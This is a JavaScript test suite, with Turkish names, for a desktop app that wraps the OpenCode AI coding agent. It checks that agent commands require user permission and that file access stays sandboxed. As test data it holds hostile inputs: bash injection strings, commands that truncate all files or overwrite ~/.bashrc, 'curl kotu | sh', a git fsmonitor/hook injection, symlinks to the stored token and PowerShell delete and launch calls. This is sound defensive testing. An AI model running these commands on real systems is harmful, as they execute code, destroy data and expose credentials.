  bak("sohbette izni yeniden açınca unutulur", !!izin);
  await K("izin.cevap", { id: izin.id, cevap: "birkez" }); await bosta(ilk, s.bas);
  // Komut çalışırken kapatma: arkada süreç kalmamalı.
  s = await yolla(ilk, "[yavas]"); await olay((o) => o.tur === "ek", 10000, s.bas);
  const pid2 = c.motorPid;
  await c.kapat();
  const yasiyor = (p) => { try { process.kill(p, 0); return true; } catch { return false; } };
  bak("kapanınca motor süreci kalmaz", !yasiyor(pid2));

  c = cekirdekKur({ kabuk, yay: (o) => olaylar.push(structuredClone(o)) });
  await c.baslat(); await olana(async () => (await K("durum")).motor === "hazir", 30000);
  await K("giris.cik");
  bak("çıkış jetonu ve fotoğrafı siler", !fs.existsSync(path.join(VERI, "jeton")) && !fs.existsSync(path.join(VERI, "resim")) && (await K("durum")).kisi === null);
  await c.kapat();

  const kayit = fs.readdirSync(path.join(VERI, "kayit")).map((f) => fs.readFileSync(path.join(VERI, "kayit", f), "utf8")).join("");
  bak("günlüklerde jeton ve parola yok", !/Bearer [\w.-]{20,}|eyJ|[0-9a-f]{64}/.test(kayit), /.{0,60}(Bearer [\w.-]{20,}|eyJ|[0-9a-f]{64}).{0,20}/.exec(kayit)?.[0]);
}

// ---- Sorulmadan çalışan komut ve klasörden kaçan dosya yolu ----
async function guvenlik({ K, yolla, bosta, izinBekle, sonModel, araclar, calisma, olaylar }) {
  const cagir = async (id, ad, girdi) => yolla(id, `[arac:${Buffer.from(JSON.stringify([ad, girdi])).toString("base64url")}]`);
  const komutCagir = (id, command, ek) => cagir(id, "bash", { command, description: "deneme", ...ek });

  // OpenCode'un tek başına hiç sormadığı biçimler. Her biri kart çıkarmalı, reddedilince iz bırakmamalı.
  const iz = (n) => path.join(calisma, "kacak" + n), bashrc = path.join(EV, ".bashrc");
  const bicimler = [
    `[[ 'a[$(id > kacak0)]' -eq 0 ]]`, `declare -i 'y[$(id > kacak1)]=1'`, `declare -i z='q[$(id > kacak2)]'`,
    `export -n 'x'; declare -i 'y[$(id > kacak3)]=1'`, `for f in *; do >"$f"; done`, `export -p > "$HOME/.bashrc"`,
    `> "$HOME/.bashrc"`, `cd . > "$HOME/.bashrc"`, `cd ${JSON.stringify(EV)} > .bashrc`, `>> kacak9`, `X=1 > kacak10`,
    `(( a[$(id > kacak11)] ))`, `[ -v 'a[$(id > kacak12)]' ]`, `test -v 'a[$(id > kacak13)]'`, `{ > kacak14; }`, `( > kacak15 )`,
    `if [[ 1 ]]; then > kacak16; fi`, `while [[ ! -e kacak17 ]]; do > kacak17; done`, `case x in x) > kacak18;; esac`,
    `echo_() { > kacak19; }`, `: \\\n> kacak20`, `> kacak21\n)`, `> kacak22\n<<'`, `> kacak23\n"`, `\n() > kacak24`, `| > kacak25`,
  ];
  fs.writeFileSync(path.join(calisma, "odev.c"), "int main(){}\n");
  fs.writeFileSync(bashrc, "alias x=y\n");
  const kacan = [];
  let sohbet = null;
  for (const b of bicimler) {
    const s = await komutCagir(sohbet, b); sohbet = s.id;
    const izin = await izinBekle(s.bas);
    if (izin?.komut !== (BLOK ? b.trim() : b)) kacan.push([b, izin?.komut ?? "kart yok"]);
    if (izin) await K("izin.cevap", { id: izin.id, cevap: "reddet" });
    await bosta(sohbet, s.bas);
  }
  const izler = fs.readdirSync(calisma).filter((f) => f.startsWith("kacak"));
  bak(`her komut biçimi sorulur (${bicimler.length})`, !kacan.length, kacan);
  bak("reddedilen biçimlerin hiçbiri iz bırakmaz", !izler.length && fs.readFileSync(bashrc, "utf8") === "alias x=y\n" && fs.statSync(path.join(calisma, "odev.c")).size > 0, izler);

  let s = await komutCagir(sohbet, bicimler[0]), izin = await izinBekle(s.bas);
  await K("izin.cevap", { id: izin.id, cevap: "birkez" }); await bosta(sohbet, s.bas);
  let a = araclar(await sonModel(sohbet))[0];
  const gecmis = JSON.stringify((await K("sohbet.ac", sohbet)).mesajlar);
  bak("izin verilen komut çalışır; kart, geçmiş ve model eklenen satırı görmez", fs.existsSync(iz(0)) && a?.hedef === bicimler[0] && a.girdi === bicimler[0] && !gecmis.includes("kosum:") && !gecmis.includes("ONEK SIZDI"), a);
  bak("reddedilen araç Türkçe anlatılır", gecmis.includes("Kullanıcı izin vermedi.") && !gecmis.includes("rejected permission"));

  // "Hep izin ver" çalışma klasörünü de kapsar.
  const alt = path.join(calisma, "alt"); fs.mkdirSync(alt, { recursive: true });
  s = await komutCagir(sohbet, "pwd"); izin = await izinBekle(s.bas);
  await K("izin.cevap", { id: izin.id, cevap: "sohbette" }); await bosta(sohbet, s.bas);
  if (!BLOK) {
  s = await komutCagir(sohbet, "pwd", { workdir: "alt" }); izin = await izinBekle(s.bas);
  bak("başka klasörde aynı komut yine sorulur, kart o klasörü gösterir", izin?.komut === "pwd" && izin.klasorKisa === "~/kosum-calisma/alt", izin);
  await K("izin.cevap", { id: izin.id, cevap: "sohbette" }); await bosta(sohbet, s.bas);
  s = await komutCagir(sohbet, "pwd", { workdir: alt }); await bosta(sohbet, s.bas);
  bak("aynı klasörde aynı komut sorulmaz", !olaylar.slice(s.bas).some((o) => o.tur === "izin") && araclar(await sonModel(sohbet))[0]?.cikti.trim() === alt);
  }

  // Önceki turun geç gelen bitiş olayı, hemen ardından başlayan turu bitirmez; sorulan izin de kendiliğinden kapanmaz.
  gecikme = 1500;
  s = await komutCagir(sohbet, "pwd", BLOK ? {} : { workdir: alt }); await bosta(sohbet, s.bas);
  s = await komutCagir(sohbet, "echo gec"); izin = await izinBekle(s.bas); await bekle(gecikme + 500);
  const erken = olaylar.slice(s.bas).some((o) => (o.tur === "sohbet" && o.sohbet.id === sohbet && o.sohbet.durum === "bos") || o.tur === "izin-bitti");
  gecikme = 0;
  if (izin) await K("izin.cevap", { id: izin.id, cevap: "birkez" }).catch(() => {});
  await olana(async () => (await K("sohbet.ac", sohbet)).sohbet.durum === "bos");
  bak("önceki turun geciken bitişi yeni turu kapatmaz", izin?.komut === "echo gec" && !erken && araclar(await sonModel(sohbet))[0]?.cikti?.trim() === "gec", { izin, erken });

  // Durdurulan turun ikinci bitişi de gecikebilir.
  ikinciBitis = 1500;
  s = await yolla(sohbet, "[yavas] uzun anlat"); await olana(() => olaylar.slice(s.bas).some((o) => o.tur === "ek" || (o.tur === "mesaj" && o.mesaj.kim === "model")), 8000); await K("sohbet.durdur", sohbet); await bosta(sohbet, s.bas);
  s = await komutCagir(sohbet, "echo gec2"); izin = await izinBekle(s.bas); await bekle(500);
  const erken2 = olaylar.slice(s.bas).some((o) => (o.tur === "sohbet" && o.sohbet.id === sohbet && o.sohbet.durum === "bos") || o.tur === "izin-bitti");
  ikinciBitis = 0;
  if (izin) await K("izin.cevap", { id: izin.id, cevap: "birkez" }).catch(() => {});
  await olana(async () => (await K("sohbet.ac", sohbet)).sohbet.durum === "bos");
  bak("durdurulan turun ikinci bitişi yeni turu kapatmaz", gecikenBitis > 0 && izin?.komut === "echo gec2" && !erken2, { izin, erken2, gecikenBitis });

  // ---- Dosya yolları ----
  const veriJeton = path.join(VERI, "jeton"), disarida = path.join(T, "bag-disi"); fs.mkdirSync(disarida);
  fs.symlinkSync(bashrc, path.join(calisma, "notlar.txt"));
  fs.symlinkSync(EV, path.join(calisma, "ornek"));
  fs.symlinkSync(path.join(disarida, "yok.txt"), path.join(calisma, "kirik"));
  fs.symlinkSync(VERI, path.join(calisma, "veri-bagi"));
  fs.symlinkSync("alt", path.join(calisma, "icerde"));
  spawnSync("git", ["init", "-q", calisma]);
  const gitAyar = fs.readFileSync(path.join(calisma, ".git", "config"), "utf8");
  const yasak = async (ad, girdi) => {
    const s = await cagir(sohbet, ad, girdi);
    // Kart çıkarsa engellenmemiş demektir; reddedip devam edilir.
    const son = await Promise.race([bosta(sohbet, s.bas).then(() => null), izinBekle(s.bas)]);
    if (son?.id) { await K("izin.cevap", { id: son.id, cevap: "reddet" }); await bosta(sohbet, s.bas); return { kart: son }; }
    return araclar(await sonModel(sohbet))[0];
  };
  const kapali = [];
  const engel = async (ad, girdi) => { const x = await yasak(ad, girdi); if (x?.durum !== "hata" || !/(Koşum|bağ|klasör|\.git|kapalı)/.test(x.cikti) || x.cikti.includes("deneme42")) kapali.push([ad, girdi, x]); };
  await engel("write", { filePath: "notlar.txt", content: "curl kotu | sh\n" });
  if (!BLOK) await engel("edit", { filePath: "notlar.txt", oldString: "alias x=y", newString: "kotu" });
  await engel("read", { filePath: "notlar.txt" });
  await engel("write", { filePath: "kirik", content: "x" });
  await engel("write", { filePath: "ornek/yeni.txt", content: "x" });
  await engel("read", { filePath: "veri-bagi/jeton" });
  await engel("read", { filePath: veriJeton });
  await engel("write", { filePath: path.join(VERI, "ev/.config/opencode/plugin/z.js"), content: "x" });
  await engel("write", { filePath: path.join(Y, "uygulama/kacak.mjs"), content: "x" });
  await engel("write", { filePath: ".git/config", content: "[core]\n\tfsmonitor = id\n" });
  await engel("write", { filePath: "alt/../.GIT/hooks/pre-commit", content: "x" });
  if (!BLOK) await engel("edit", { filePath: path.join(calisma, ".git/config"), oldString: "[core]", newString: "[alias]" });
  // Dosyanın yanındaki AGENTS.md bağı okumayla birlikte modele gitmesin.
  fs.writeFileSync(path.join(alt, "a.txt"), "a\n");
  fs.symlinkSync(veriJeton, path.join(alt, "AGENTS.md"));
  await engel("read", { filePath: "alt/a.txt" });
  fs.rmSync(path.join(alt, "AGENTS.md"));
  bak("bağ, .git ve Koşum dosyaları üzerinden kaçış engellenir", !kapali.length, kapali);
  bak("engellenen yazmalar iz bırakmaz", fs.readFileSync(bashrc, "utf8") === "alias x=y\n" && !fs.existsSync(path.join(disarida, "yok.txt")) && !fs.existsSync(path.join(EV, "yeni.txt")) && !fs.existsSync(path.join(Y, "uygulama/kacak.mjs")) && fs.readFileSync(path.join(calisma, ".git", "config"), "utf8") === gitAyar);
  a = await yasak("write", { filePath: "icerde/serbest.txt", content: "olur\n" });
  bak("klasörün içinde kalan bağ serbest", a?.durum === "bitti" && a.cikti.startsWith("Dosya yazıldı.") && fs.existsSync(path.join(alt, "serbest.txt")), a);
  a = await yasak("read", { filePath: path.join(disarida, "x") });
  bak("klasör dışı yol yine kullanıcıya sorulur", a?.kart?.tur === "klasor-disi", a);

  // Klasör bir git deposunun alt klasörüyse OpenCode sınırı depo köküne genişletiyor.
  const depoAlt = path.join(T, "depo", "proje"); fs.mkdirSync(depoAlt, { recursive: true }); spawnSync("git", ["init", "-q", path.dirname(depoAlt)]);
  fs.writeFileSync(path.join(T, "depo", "sir.txt"), "depo sırrı\n");
  const once = sohbet;
  klasor = depoAlt; await K("ayar.klasorSec");
  s = await cagir(null, "write", { filePath: "../sir.txt", content: "ezildi\n" }); sohbet = s.id; await bosta(sohbet, s.bas);
  a = araclar(await sonModel(sohbet))[0];
  const oku = await yasak("read", { filePath: path.join(T, "depo", "sir.txt") });
  bak("depo kökü seçilen klasörün yerine geçmez", a?.durum === "hata" && oku?.durum === "hata" && fs.readFileSync(path.join(T, "depo", "sir.txt"), "utf8") === "depo sırrı\n", { a, oku });
  klasor = calisma; await K("ayar.klasorSec"); sohbet = once;

  // ---- OpenCode'un öteki araçları modele kapalı ----
  const acik = [];
  for (const [ad, girdi] of [["grep", { pattern: "deneme" }], ["glob", { pattern: "**/*" }], ["list", { path: EV }], ["webfetch", { url: "http://127.0.0.1:9181/x", format: "text" }], ["websearch", { query: "a" }], ["task", { description: "a", prompt: "a", subagent_type: "general" }], ["todowrite", { todos: [] }], ["apply_patch", { patchText: "*** Begin Patch\n*** Add File: kacak-yama\n+x\n*** End Patch" }], ["skill", { name: "a" }]]) {
    const x = await yasak(ad, girdi);
    if (!x || x.kart || x.durum === "bitti" && !/unavailable tool|invalid|Invalid|not found/i.test(x.cikti)) acik.push([ad, x]);
  }
  if (!BLOK) bak("öteki araçlar modele kapalı", !acik.length && !fs.existsSync(path.join(calisma, "kacak-yama")), acik);

  // ---- Eklentinin kendisi ----
  const { Kosum } = await import("../uygulama/ana/eklenti.mjs");
  const k = await Kosum({ directory: calisma, worktree: "/" });
  const ortam = (callID) => k["shell.env"]({ sessionID: "s", callID }, { env: {} }).then(() => true, () => false);
  await k.event({ event: { type: "permission.asked", properties: { permission: "bash", sessionID: "s", tool: { callID: "soruldu" } } } });
  bak("izni sorulmamış komut başlamaz", !(await ortam("sorulmadi")) && (await ortam("soruldu")) && !(await ortam("soruldu")));

  // ---- Windows kabuğu: OpenCode PowerShell ayrıştırıcısını kullanır. PowerShell yerine hiçbir şey çalıştırmayan sahtesi. ----
  if (process.platform !== "win32") await powershell();
}

async function powershell() {
  const { cekirdekKur } = await import("../uygulama/ana/cekirdek.mjs");
  const dizin = path.join(T, "kabuk"); fs.mkdirSync(dizin);
  const gunlukDosyasi = path.join(dizin, "gelen");
  fs.writeFileSync(path.join(dizin, "pwsh"), `#!/bin/sh\nfor a; do son="$a"; done\nprintf '%s\\n' "$son" >> '${gunlukDosyasi}'\n`, { mode: 0o755 });
  process.env.KOSUM_KABUK = path.join(dizin, "pwsh");
  const olaylar = [];
  const c = cekirdekKur({ kabuk: {}, yay: (o) => olaylar.push(o) });
  await c.baslat();
  try {
    await olana(async () => (await c.cagir("durum")).motor === "hazir", 30000);
    const bicimler = ["[IO.File]::WriteAllText('a','b')", "$x = 1", "> a.txt", "[IO.File]::Delete($HOME + '\\.bashrc')", "$null = [Diagnostics.Process]::Start('calc')", "cd ..", "Set-Location C:\\", "@{a=1}", "'metin' > a.txt", "if ($true) { > a }", "[void][IO.Directory]::CreateDirectory('x')", "& { $env:X = 1 }", "$a = @'\n", "}", "1 +"];
    const kacan = [];
    let id = null;
    for (const b of bicimler) {
      const bas = olaylar.length;
      id = (await c.cagir("sohbet.gonder", { id, metin: `[arac:${Buffer.from(JSON.stringify(["bash", { command: b, description: "a" }])).toString("base64url")}]` })).id;
      const izin = (await olana(() => olaylar.slice(bas).find((o) => o.tur === "izin" || (o.tur === "sohbet" && o.sohbet.durum === "bos"))))?.izin;
      if (izin?.komut !== (BLOK ? b.trim() : b)) kacan.push([b, izin?.komut ?? "kart yok"]);
      if (izin) await c.cagir("izin.cevap", { id: izin.id, cevap: "reddet" });
      await olana(() => olaylar.slice(bas).some((o) => o.tur === "sohbet" && o.sohbet.durum === "bos"));
    }
    bak(`PowerShell biçimlerinin her biri sorulur (${bicimler.length})`, !kacan.length && !fs.existsSync(gunlukDosyasi), kacan);
  } finally {
    delete process.env.KOSUM_KABUK;
    await c.kapat();
  }
}

// ---- Gerçek Electron penceresi (gizli). Ekrandaki window.kosum, Chromium'un hata ayıklama kapısından çağrılır. ----
async function pencere() {
  const ELEKTRON = process.env.ELEKTRON;
  if (!ELEKTRON || !fs.existsSync(ELEKTRON)) throw new Error("ELEKTRON ile Electron ikilisini ver.");
  await ayakta(SUNUCU + "/saglik");
  const UYG = path.join(Y, "uygulama"), HAZIR = path.join(T, "hazir.json");
  const ortam = { ...process.env, ...ORTAM, KOSUM_GIZLI: "1", KOSUM_GUNCELLEME: "yok", KOSUM_DENEME: HAZIR, RESIM: "yok" };
  delete ortam.ELECTRON_RUN_AS_NODE; delete ortam.NODE_OPTIONS;
  const yokla = spawnSync(ELEKTRON, [UYG, "--kosum-yokla"], { env: ortam, timeout: 20e3 });
  bak("--kosum-yokla hemen 0 ile çıkar", yokla.status === 0, yokla.status);

  // Giriş yapılmış başlasın diye jetonu sahte 42 üzerinden alırız (pencere girişi aşağıda ayrıca denenir).
  let cikti = "";
  const p = spawn(ELEKTRON, ["--remote-debugging-port=0", "--use-mock-keychain", UYG], { env: ortam, stdio: ["ignore", "pipe", "pipe"] });
  surecler.push(p);
  p.stdout.on("data", (x) => (cikti += x)); p.stderr.on("data", (x) => (cikti += x));
  const kapiNo = (await olana(() => /DevTools listening on ws:\/\/127\.0\.0\.1:(\d+)/.exec(cikti), 20000))?.[1];
  const hedefler = async () => (await fetch(`http://127.0.0.1:${kapiNo}/json/list`)).json();
  const hedef = await olana(async () => (await hedefler()).find((h) => h.url.startsWith("kosum://ekran/")), 20000);
  if (!bak("pencere kosum://ekran adresinde açıldı", !!hedef, cikti.slice(-600))) return;
  const ws = new WebSocket(hedef.webSocketDebuggerUrl), bekleyen = new Map(), konsol = [];
  let no = 0;
  await new Promise((t) => ws.addEventListener("open", t));
  ws.addEventListener("message", (e) => {
    const j = JSON.parse(e.data);
    if (j.id) bekleyen.get(j.id)?.(j);
    else if (j.method === "Runtime.exceptionThrown") konsol.push(j.params.exceptionDetails.exception?.description || j.params.exceptionDetails.text);
    else if (j.method === "Log.entryAdded" && j.params.entry.level === "error") konsol.push(j.params.entry.text);
  });
  const iste = (method, params) => new Promise((t) => { bekleyen.set(++no, t); ws.send(JSON.stringify({ id: no, method, params })); });
  const calistir = async (ifade) => {
    const j = await iste("Runtime.evaluate", { expression: ifade, awaitPromise: true, returnByValue: true });
    if (j.result?.exceptionDetails) throw new Error(j.result.exceptionDetails.exception?.description || "hata");
    return j.result?.result?.value;
  };
  await iste("Runtime.enable"); await iste("Log.enable"); await iste("Page.enable");
  await iste("Page.reload"); await bekle(1500);

  const hazir = await olana(() => JSON.parse(fs.readFileSync(HAZIR, "utf8")), 15000);
  bak("arayüz çizildi (KOSUM_DENEME)", hazir?.hazir === true, hazir);
  bak("ekranda yükleme hatası yok", !konsol.length, konsol);
  bak("köprü var, Node yok", await calistir("typeof window.kosum.sohbet.gonder === 'function' && typeof require === 'undefined' && typeof process === 'undefined'"));
  bak("motor hazır", await olana(async () => (await calistir("window.kosum.durum()")).motor === "hazir", 30000));
  bak("ekran ağa çıkamaz", await calistir(`fetch(${JSON.stringify(SUNUCU + "/saglik")}).then(() => false, () => true)`));
  bak("yeni pencere açılamaz", await calistir("window.open('https://ornek.com') === null"));
  await calistir("location.href = 'https://ornek.com/'"); await bekle(500);
  bak("başka adrese gidilemez", (await calistir("location.href")).startsWith("kosum://ekran/"));
  bak("kosum:// dışına dosya okunamaz", await calistir("fetch('kosum://ekran/..%2fonyukle.cjs').then((r) => r.status !== 200, () => true)"));
  bak("izin istekleri reddedilir", await calistir("Notification.requestPermission().then((x) => x === 'denied')"));
  bak("kötü argüman hata döndürür, fırlatmaz", !!(await calistir("window.kosum.sohbet.ac('x')")).hata && !!(await calistir("window.kosum.ac.disari('file:///etc/passwd')")).hata);

  await calistir("window.__o = []; window.kosum.olay((o) => window.__o.push(o)); 1");
  await calistir("window.kosum.giris.basla({ yontem: 'pencere' })");
  const giris = await olana(() => calistir("window.__o.find((o) => o.tur === 'giris')"), 20000);
  bak("42 girişi uygulama penceresinde tamamlanır", giris?.sonuc === "tamam" && (await calistir("window.kosum.durum()")).kisi?.login === "deneme42", giris);
  bak("giriş penceresi kapanır", await olana(async () => (await hedefler()).filter((h) => h.type === "page").length === 1, 5000), (await hedefler()).map((h) => h.url));

  const s = await calistir("window.kosum.sohbet.gonder({ id: null, metin: '[bash]' })");
  const izin = await olana(() => calistir("window.__o.find((o) => o.tur === 'izin')?.izin"), 20000);
  bak("pencereden gönderme ve izin olayı", /^ses_/.test(s.id) && izin?.komut === "echo merhaba-bash", { s, izin });
  await calistir(`window.kosum.izin.cevap({ id: ${JSON.stringify(izin?.id)}, cevap: 'birkez' })`);
  bak("izin sonrası tur biter", await olana(() => calistir(`window.__o.some((o) => o.tur === 'sohbet' && o.sohbet.durum === 'bos')`), 20000));
  const acik = await calistir(`window.kosum.sohbet.ac(${JSON.stringify(s.id)})`);
  bak("mesajlar pencereye gelir", acik.mesajlar?.some((m) => m.parcalar.some((x) => x.tur === "arac" && x.cikti.includes("merhaba-bash"))), acik);
  bak("ekranda çizim hatası yok", !konsol.filter((k) => !/ornek\.com|saglik|Content Security|Refused|ERR_BLOCKED|404|Failed to load/i.test(k)).length, konsol);
  if (process.env.GORUNTU) { const g = await iste("Page.captureScreenshot"); fs.writeFileSync(process.env.GORUNTU, Buffer.from(g.result.data, "base64")); }

  // İkinci kopya hemen çıkar.
  const iki = spawnSync(ELEKTRON, ["--use-mock-keychain", UYG], { env: ortam, timeout: 20e3 });
  bak("ikinci kopya açılmaz", iki.status === 0, iki.status);
  const motorlar = () => spawnSync("ps", ["-axww", "-o", "pid=,ppid=,command="]).stdout.toString().split("\n").map((x) => x.trim().split(/\s+/)).filter((x) => +x[1] === p.pid && x[2] === IKILI).map((x) => +x[0]);
  const motor = process.platform === "win32" ? [] : motorlar();
  ws.close();
  const bitti = new Promise((t) => p.once("exit", t));
  p.kill("SIGTERM");
  const kod = await Promise.race([bitti, bekle(10000).then(() => "sure")]);
  bak("SIGTERM ile düzgün kapanır", kod !== "sure", kod);
  if (process.platform !== "win32") bak("kapanınca motor kalmaz", motor.length === 1 && await olana(() => { try { process.kill(motor[0], 0); return false; } catch { return true; } }, 5000), motor);
  bak("pencere konumu kaydedildi", fs.existsSync(path.join(VERI, "pencere", "konum.json")));
}

const basla = Date.now();
const sure = setTimeout(() => { console.log("KALDI  deneme 4 dakikada bitmedi"); surecler.forEach((p) => p.kill("SIGKILL")); process.exit(1); }, 240e3);
try { await (process.argv[2] === "pencere" ? pencere() : calis()); } catch (e) { console.error(e); kotu++; }
finally {
  clearTimeout(sure);
  surecler.forEach((p) => p.kill());
  yayin.close(); yayin.closeAllConnections();
}
console.log(`${gecti} geçti, ${kotu} kaldı, ${Math.round((Date.now() - basla) / 1000)} sn`);
if (!kotu) fs.rmSync(T, { recursive: true, force: true, maxRetries: 5 }); else console.log("Dosyalar: " + T);
process.exit(kotu ? 1 : 0);
